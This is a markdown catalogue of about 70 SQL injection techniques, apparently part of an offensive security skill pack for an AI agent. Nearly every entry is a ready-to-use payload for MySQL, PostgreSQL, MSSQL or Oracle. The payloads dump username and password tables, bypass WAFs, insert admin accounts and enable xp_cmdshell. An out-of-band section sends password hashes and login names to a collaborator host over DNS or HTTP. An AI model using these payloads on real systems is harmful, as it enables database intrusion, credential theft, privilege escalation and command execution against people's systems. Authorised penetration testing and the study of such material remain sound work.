# SQLi Technique Catalog (70+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload/command and when to use it. Grouped §A–§I. Foundation is PortSwigger; advanced
entries draw on HackTricks, PayloadsAllTheThings, DBMS docs, and real bounty/CVE writeups.
Replace destructive actions with read-only PoCs in client work. Legend: `‹…›` placeholder
· `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 10 · §B 7 · §C 11 · §D 6 · §E 6 · §F 6 · §G 8 · §H 10 · §I 6 =
> **70** distinct techniques. Pick by context (`02`) and DBMS (`04`).

---

## §A — Detection & confirmation primitives

**▸ A1. Single-quote fault probe.** Append `'`; a 500/stack-trace/changed page that a
benign value doesn't cause = SQL parse error.
```sql
'        -- then '' (two quotes) should "repair" it if it's really a string context
```

**▸ A2. Double-quote / backslash probe.** When `'` is filtered or escaped. `\` can eat the
app's escaper; `"` tests double-quoted string contexts.
```sql
\        "        \'        %bf%27   (multibyte quote-escaping bypass, GBK)
```

**▸ A3. Numeric arithmetic equivalence ★.** Prove unquoted numeric injection with no
metacharacters at all.
```sql
id=3-0      id=4-1 (→ page for 3)      id=3*1      id=(3)
```

**▸ A4. Boolean parity (string & numeric) ★.** Two inputs that are logically TRUE vs FALSE
should yield two distinguishable responses.
```sql
' AND '1'='1      vs      ' AND '1'='2
1 AND 1=1          vs      1 AND 1=2
```

**▸ A5. String-concatenation fingerprint.** The concat that returns the *same* string
reveals the DBMS (see `04`).
```sql
'a'||'b'  (Oracle/PostgreSQL/SQLite/DB2)   'a' 'b' / CONCAT('a','b')  (MySQL)   'a'+'b'  (MSSQL)
```

**▸ A6. Comment-terminator probe.** Confirm you can truncate the rest of the query.
```sql
'-- -        '#        '/*        1-- -        1#
```
⚑ MySQL `--` needs a following space/control char; `-- -` is the safe idiom. `#` is
MySQL-only. `--` works everywhere; `/* */` is universal inline.

**▸ A7. Time-delay confirmation ★.** The one probe that works fully blind, no reflection,
no error. Compare TRUE-delay vs FALSE-baseline.
```sql
' AND SLEEP(5)-- -                                  (MySQL)
'||pg_sleep(5)--                                    (PostgreSQL)
';WAITFOR DELAY '0:0:5'--                            (MSSQL)
' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1-- -         (Oracle)
```

**▸ A8. OOB callback confirmation.** Force a DNS/HTTP lookup to your collaborator —
confirms silent, response-channel-dead injections (`06`, §F).
```sql
' UNION SELECT LOAD_FILE('\\\\‹ID›.oast.site\\x')-- -   (MySQL/Windows)
```

**▸ A9. Odd/even quote & conditional-response probe.** Build an explicit TRUE/FALSE pair
that collapses other variables (useful when baseline is noisy).
```sql
' OR 1=1 LIMIT 1-- -        ' OR 1=2 LIMIT 1-- -
```

**▸ A10. Stacked-query probe.** Detect whether the driver allows batching.
```sql
'; SELECT 1-- -        1; SELECT pg_sleep(5)--     (delay confirms stacking is live)
```

---

## §B — UNION-based extraction

**▸ B1. Column count via `ORDER BY` ★.** Increment until it errors; last working number =
column count.
```sql
' ORDER BY 1-- -     ' ORDER BY 2-- -   ... ' ORDER BY 9-- -   (error at N+1)
```

**▸ B2. Column count via `NULL` padding.** `UNION SELECT NULL,NULL,...` until no type/count
error; `NULL` is type-agnostic.
```sql
' UNION SELECT NULL-- -      ' UNION SELECT NULL,NULL-- -   ...
```

**▸ B3. Data-type / reflected-column discovery.** Find which column renders a string by
placing a marker in each slot.
```sql
' UNION SELECT 'a',NULL,NULL-- -   ' UNION SELECT NULL,'a',NULL-- -  ...
-- Oracle needs FROM dual: ' UNION SELECT 'a',NULL FROM dual-- -
```

**▸ B4. Single-column squeeze.** Only one string column? Concatenate everything into it.
```sql
' UNION SELECT NULL,CONCAT(username,0x3a,password),NULL FROM users-- -   (MySQL)
' UNION SELECT NULL,username||':'||password FROM users-- -              (PG/Oracle/SQLite)
```

**▸ B5. Multi-row aggregation.** Collapse many rows into one cell to dump a table in a
single request.
```sql
... GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a)        (MySQL)
... STRING_AGG(username||':'||password, chr(10))               (PostgreSQL/MSSQL)
... LISTAGG(username||':'||password,chr(10)) WITHIN GROUP(ORDER BY username)  (Oracle)
```

**▸ B6. `INFORMATION_SCHEMA` enumeration ★.** Standard catalog on MySQL/PG/MSSQL/DB2.
```sql
' UNION SELECT table_name,NULL FROM information_schema.tables-- -
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'-- -
```

**▸ B7. Non-INFORMATION_SCHEMA catalogs (Oracle/SQLite).** Oracle has no
`information_schema`; use its data dictionary. SQLite uses `sqlite_master`.
```sql
-- Oracle
' UNION SELECT table_name,NULL FROM all_tables-- -
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'-- -
-- SQLite
' UNION SELECT name,sql FROM sqlite_master WHERE type='table'-- -
```

---

## §C — Error-based extraction

**▸ C1. MySQL `extractvalue()` (XPath) ★.** Data after `~` appears in the XPath error.
```sql
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -
```
⚑ ~32-char output limit — use `SUBSTRING`/`MID` to page through long values.

**▸ C2. MySQL `updatexml()`.** Same idea, different function (filter diversity).
```sql
' AND updatexml(1,concat(0x7e,(SELECT user())),1)-- -
```

**▸ C3. MySQL `exp()` / double overflow.** For MySQL ≥5.5 where XPath funcs are filtered.
```sql
' AND exp(~(SELECT * FROM (SELECT @@version)x))-- -
' AND GTID_SUBSET(@@version,1)-- -               (5.6+ alt)
```

**▸ C4. MySQL geometry / BIGINT overflow.** More error-func variety.
```sql
' AND polygon((SELECT * FROM (SELECT * FROM (SELECT @@version)a)b))-- -
' OR (SELECT 1 FROM (SELECT COUNT(*),concat((SELECT @@version),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
```

**▸ C5. MySQL duplicate-entry `floor(rand())` ★.** Classic group-by collision; very
portable across old versions.
```sql
' AND (SELECT 1 FROM(SELECT COUNT(*),concat(0x7e,(SELECT ‹data›),0x7e,floor(rand(0)*2))x FROM information_schema.plugins GROUP BY x)a)-- -
```

**▸ C6. MSSQL type-conversion error ★.** Convert a string result to `int` — the value is
in the message.
```sql
' AND 1=CONVERT(int,(SELECT @@version))-- -
' AND 1=CAST((SELECT TOP 1 name FROM sysobjects WHERE xtype='U') AS int)-- -
```

**▸ C7. MSSQL quote-less arithmetic error.** When quotes/`CONVERT` are filtered.
```sql
1/(SELECT CASE WHEN (1=1) THEN 0 ELSE 1 END)        -- divide-by-zero oracle
```

**▸ C8. Oracle `XMLType()` error ★.** Oracle's error-based workhorse.
```sql
' AND 1=(SELECT UPPER(XMLType(chr(60)||chr(58)||(SELECT user FROM dual)||chr(62))) FROM dual)-- -
```

**▸ C9. Oracle `ctxsys.drithsx.sn` / `dbms_utility`.** Alternate Oracle error vectors.
```sql
' AND 1=ctxsys.drithsx.sn(1,(SELECT user FROM dual))-- -
' AND 1=(SELECT dbms_utility.sqlid_to_sqlhash((SELECT banner FROM v$version WHERE rownum=1)) FROM dual)-- -
```

**▸ C10. PostgreSQL cast error ★.** Cast text to a numeric/int → "invalid input syntax"
carries the data.
```sql
' AND 1=CAST((SELECT current_user) AS int)-- -
'||CAST((SELECT version()) AS numeric)--
```

**▸ C11. PostgreSQL `XMLPARSE` / `query_to_xml` error.** Alternate PG error channel.
```sql
' AND 1=CAST((SELECT string_agg(usename,',') FROM pg_user) AS int)-- -
```

---

## §D — Boolean-based blind extraction

**▸ D1. Boolean oracle baseline ★.** Establish the TRUE vs FALSE response signatures.
```sql
' AND 1=1-- -   (TRUE)        ' AND 1=2-- -   (FALSE)
```

**▸ D2. `SUBSTRING` equality walk.** Guess each char with `=`.
```sql
' AND SUBSTRING((SELECT ‹col› FROM ‹tbl› LIMIT 1),‹n›,1)='a'-- -
-- Oracle: SUBSTR(...,n,1)   MSSQL: SUBSTRING(...,n,1)
```

**▸ D3. `ASCII` + binary search ★.** 7 requests/char via `>` comparisons instead of 95.
```sql
' AND ASCII(SUBSTRING((SELECT ‹col› FROM ‹tbl› LIMIT 1),‹n›,1))>64-- -
```

**▸ D4. `LIKE`/pattern oracle.** When `=`/`SUBSTRING` are filtered.
```sql
' AND (SELECT ‹col› FROM ‹tbl› LIMIT 1) LIKE 'a%'-- -
' AND (SELECT ‹col› FROM ‹tbl› LIMIT 1) LIKE 'ab%'-- -
```

**▸ D5. Conditional-error boolean oracle.** No visible boolean diff, but errors toggle —
turn an error into a boolean bit (great in `ORDER BY`/`LIMIT`).
```sql
' AND (SELECT CASE WHEN (‹cond›) THEN 1 ELSE 1/0 END)-- -   (FALSE → div-by-zero error)
```
See [Synacktiv: blind error-based → boolean (PostgreSQL ORDER BY)](https://www.synack.com/exploits-explained/blind-sql-injection-postgresql-order-by/).

**▸ D6. Row-count / `EXISTS` probe.** Confirm table/row existence before char-walking.
```sql
' AND (SELECT COUNT(*) FROM users)>0-- -
' AND EXISTS(SELECT 1 FROM users WHERE username='admin')-- -
```

---

## §E — Time-based blind extraction

**▸ E1. MySQL conditional `SLEEP` ★.**
```sql
' AND IF(ASCII(SUBSTRING((SELECT ‹col› FROM ‹tbl› LIMIT 1),‹n›,1))>77,SLEEP(5),0)-- -
```

**▸ E2. MySQL `BENCHMARK`.** When `SLEEP` is filtered — CPU burn as the delay.
```sql
' AND IF(1=1,BENCHMARK(5000000,SHA1('x')),0)-- -
```

**▸ E3. PostgreSQL `pg_sleep` + CASE ★.**
```sql
'||(SELECT CASE WHEN (ASCII(SUBSTRING((SELECT ‹col› FROM ‹tbl› LIMIT 1),‹n›,1))>77) THEN pg_sleep(5) ELSE pg_sleep(0) END)--
```

**▸ E4. MSSQL `WAITFOR DELAY` ★.**
```sql
'; IF (ASCII(SUBSTRING((SELECT TOP 1 name FROM sysobjects),‹n›,1))>77) WAITFOR DELAY '0:0:5'--
```

**▸ E5. Oracle `DBMS_PIPE.RECEIVE_MESSAGE` ★.** The clean Oracle delay (no privs needed).
```sql
' AND 1=(CASE WHEN (‹cond›) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END)-- -
```

**▸ E6. Heavy-query / cartesian delay.** DBMS-agnostic fallback when sleep funcs are
blocked — force an expensive computation conditionally.
```sql
' AND IF(1=1,(SELECT COUNT(*) FROM information_schema.columns A,information_schema.columns B,information_schema.columns C),0)-- -
-- Oracle no-func delay:
' AND 1=(SELECT COUNT(*) FROM all_users t1,all_users t2,all_users t3,all_users t4,all_users t5)-- -
```

---

## §F — Out-of-band (OOB) exfiltration

**▸ F1. MySQL `LOAD_FILE` UNC (Windows DNS/SMB) ★.** Requires `secure_file_priv` empty and
Windows host; data becomes a subdomain.
```sql
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT HEX(password) FROM users LIMIT 1),'.‹ID›.oast.site\\x'))-- -
```

**▸ F2. MSSQL `xp_dirtree` / `fn_xe_file_target_read_file` / `xp_fileexist` ★.** DNS/SMB
lookup via directory procs.
```sql
'; DECLARE @q varchar(1024); SET @q='\\'+(SELECT TOP 1 name FROM master..syslogins)+'.‹ID›.oast.site\x'; EXEC master..xp_dirtree @q--
'; EXEC master..xp_fileexist '\\‹data›.‹ID›.oast.site\x'--
```

**▸ F3. Oracle `UTL_HTTP` / `UTL_INADDR` / `HTTPURITYPE`.** HTTP or DNS egress.
```sql
' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.‹ID›.oast.site') FROM dual) IS NOT NULL-- -
' AND (SELECT UTL_HTTP.REQUEST('http://‹ID›.oast.site/'||(SELECT user FROM dual)) FROM dual) IS NOT NULL-- -
```

**▸ F4. Oracle XXE-in-DB via `extractvalue(XMLType())` ★.** Works with low privileges when
`UTL_*` is locked down — SYSTEM entity does the callout.
```sql
' AND extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'||(SELECT user FROM dual)||'.‹ID›.oast.site/">%remote;]>'),'/l') IS NOT NULL-- -
```

**▸ F5. PostgreSQL OOB via `dblink` / `COPY`.** Egress a connection or file read.
```sql
'||(SELECT dblink_connect('host=‹ID›.oast.site user=x dbname=x'))--
'; COPY (SELECT '') TO PROGRAM 'nslookup ‹data›.‹ID›.oast.site'--     (needs superuser; also RCE)
```

**▸ F6. OOB chunked encoding.** Hex/encode long values and split across multiple labels or
sequential lookups (DNS label ≤63 chars, FQDN ≤253) — iterate `SUBSTRING` offsets.
```sql
-- fire one lookup per 60-char hex chunk, offset n, then reassemble server-side
```

---

## §G — Stacked queries & query-structure injection

**▸ G1. Stacked write/privesc ★.** Second statement performs state change.
```sql
'; INSERT INTO users(username,password,role) VALUES('p','x','admin')-- -
'; UPDATE users SET role='admin' WHERE username='me'-- -
```

**▸ G2. Stacked EXEC / proc call.** Reach RCE/config procs.
```sql
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE-- -
```

**▸ G3. `ORDER BY` CASE oracle ★.** UNION/OR invalid here — order flips as a boolean bit.
```sql
ORDER BY (CASE WHEN (‹cond›) THEN username ELSE id END)
ORDER BY (SELECT CASE WHEN (‹cond›) THEN 1 ELSE 1/0 END)   -- error oracle
```

**▸ G4. `ORDER BY` index + time.** Confirm injection when only a column index is accepted.
```sql
ORDER BY (SELECT IF(1=1,1,SLEEP(5)))        (MySQL)
1,(SELECT 1 FROM (SELECT SLEEP(5))x)        (subquery delay)
```

**▸ G5. `LIMIT` injection (MySQL) ★.** UNION blocked after ORDER BY → use `PROCEDURE
ANALYSE` or a subquery/time.
```sql
LIMIT 1,1 PROCEDURE ANALYSE(extractvalue(1,concat(0x7e,(SELECT @@version))),1)
LIMIT 1 OFFSET (SELECT IF(1=1,SLEEP(5),0))
```

**▸ G6. `GROUP BY`/`HAVING` injection.** `HAVING` takes boolean expressions directly.
```sql
GROUP BY (CASE WHEN (‹cond›) THEN 1 ELSE 1/0 END)
' HAVING 1=1-- -
```

**▸ G7. INSERT extra-row / subquery.** Add a VALUES tuple or fold a subquery into a stored
value (sets up second-order read).
```sql
x',(SELECT version()))-- -
x'),('‹injected›','‹row›')-- -
```

**▸ G8. Identifier / column-name injection.** Sort/group/table name from user input.
```sql
?sort=(CASE WHEN (‹cond›) THEN name ELSE id END)        -- boolean via sort order
?sort=(SELECT SLEEP(5))                                 -- time confirm on an identifier slot
```

---

## §H — WAF / filter bypass (catalog; full detail in `05`)

**▸ H1. Inline comments to break keywords/spaces ★.**
```sql
UN/**/ION SE/**/LECT       SELECT/**/1       OR/**/1=1
```

**▸ H2. MySQL versioned comments ★.** Executes *only* in MySQL; hides keywords from WAFs.
```sql
/*!50000UNION*/ /*!50000SELECT*/ 1,2
/*!UNION*//*!SELECT*/1,2
```

**▸ H3. Case randomization.** SQL keywords are case-insensitive.
```sql
UnIoN sElEcT       SeLeCt
```

**▸ H4. Whitespace alternatives.** When spaces are stripped/blocked.
```sql
UNION(SELECT(1),(2))        -- parentheses remove the need for spaces
SELECT%09%0a%0c%0d%a01      -- tab/newline/FF/CR/vtab as separators
```

**▸ H5. `CHAR`/`HEX`/`UNHEX`/`0x` string building ★.** No quotes in the payload at all.
```sql
WHERE username=0x61646d696e                       -- 'admin' (MySQL hex literal)
WHERE username=CHAR(97,100,109,105,110)           -- portable
CONCAT(0x7e,...)                                  -- '~' without a quote
```

**▸ H6. `CONCAT`/`||`/`CONCAT_WS` quote-less strings.** Build needed literals from chars.
```sql
CONCAT_WS(0x3a,user,pass)        chr(65)||chr(66)   (PG/Oracle)
```

**▸ H7. Scientific notation / leading-dot / alias tricks.** Confuse tokenizers.
```sql
1.e(SELECT ...)        1.0union select        `UNION`(MySQL backtick-token)
```

**▸ H8. Logical / operator equivalents ★.** Dodge blocked keywords.
```sql
||  &&  instead of OR/AND       LIKE / RLIKE / REGEXP instead of =
`!=` / `<>` ; `NOT BETWEEN 0 AND` instead of `>` (sqlmap `between` tamper)
```

**▸ H9. JSON-based WAF bypass ★.** Valid SQL expressed with JSON operators the WAF's SQL
parser doesn't model (Claroty Team82).
```sql
-- PostgreSQL: '{"b":2}'::jsonb <@ '{"a":1,"b":2}'::jsonb
-- MySQL:      JSON_EXTRACT('{"id":1}','$.id')=1
-- SQLite:     '{"a":2,"c":[4,5,{"f":7}]}' -> '$.c[2].f' = 7
```
[Claroty: abusing JSON-based SQL to bypass WAF](https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf).

**▸ H10. HTTP parameter pollution (HPP) & multipart split.** Split a payload across
duplicate params / parts; the app concatenates, the WAF sees fragments.
```
?id=1/*&id=*/UNION/*&id=*/SELECT...        (server joins duplicate params)
```

---

## §I — Advanced & second-order

**▸ I1. Second-order SQLi ★.** Store a quote-bearing value (register/profile), fire where
a later query reads it unparameterized.
```sql
username = admin'-- -        -- harmless on insert, injects on the later lookup
```
Hunting workflow in `08`.

**▸ I2. Routed / double injection.** First (injectable) query's output is used to build a
second query you *can* see — inject so stage-1 returns a stage-2 payload (`08`).

**▸ I3. CTE / `WITH` injection.** Where `WITH`/subfactoring is reachable, build a
controlled result set to UNION in or to host a recursive extractor.
```sql
'; WITH t AS (SELECT password AS p FROM users) SELECT p FROM t-- -
```

**▸ I4. JSON path-function injection.** Break out of the JSON accessor string the DB
evaluates (`02` Context K).
```sql
$.a') = 1 OR 1=1-- -
```

**▸ I5. Stored-procedure / dynamic-SQL injection.** App is parameterized but a server-side
proc builds `EXEC(@sql)` / `EXECUTE IMMEDIATE` from the value (`02` Context L, `08`).
```sql
'; EXEC('SELECT '+(SELECT TOP 1 name FROM sysobjects))-- -
```

**▸ I6. ORM raw-fragment / `orderBy`/`whereRaw` injection.** User-controlled raw SQL
fragment, raw order/limit, or `queryRaw` interpolation inside an otherwise-safe ORM (`08`).
```js
// e.g. Prisma $queryRawUnsafe(`... WHERE name='${q}'`)  → classic string context
```

---

## Choosing fast

- Know the context? → `02`, then the matching §B/§C/§G breakout.
- Rows visible → §B (UNION). Errors visible → §C. Only behaviour differs → §D/§E.
- Totally silent → §E (time) or §F (OOB).
- A keyword/char is filtered → §H and `05-waf-and-filter-bypass.md`.
- Input is stored/reused, or it's an ORM/proc/JSON/GraphQL param → §I and `08`.
- Confirmed and want the whole DB → automate with sqlmap/ghauri (`10`).
